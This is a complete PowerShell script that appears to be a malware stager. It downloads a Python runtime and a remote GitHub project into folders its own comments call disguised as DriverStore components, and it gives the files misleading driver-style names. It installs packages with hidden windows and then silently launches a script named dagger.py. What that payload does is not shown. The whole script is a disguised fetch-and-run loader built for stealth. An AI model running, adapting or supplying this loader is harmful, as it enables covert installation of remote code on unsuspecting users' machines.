param (
    [string]$RunId = "0000"
)

# ==========================================
# DYNAMIC CONFIGURATION (APPDATA)
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# Folders disguised as DriverStore components inside LocalAppData
$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\drvupdate.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"
$PythonWExe = "$PythonPath\pythonw.exe"

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\wudfinstall.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden

    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

# 4. Download and Extract Project
$PrZip = "$BasePath\driver.cab"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# 5. Fix GitHub Folder Structure
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Exit 
}

# ==========================================
# 6. Run Application Invisibly
# ==========================================
Set-Location (Split-Path $TargetScript)

# Pass the RunId to Python
Start-Process -FilePath $PythonWExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden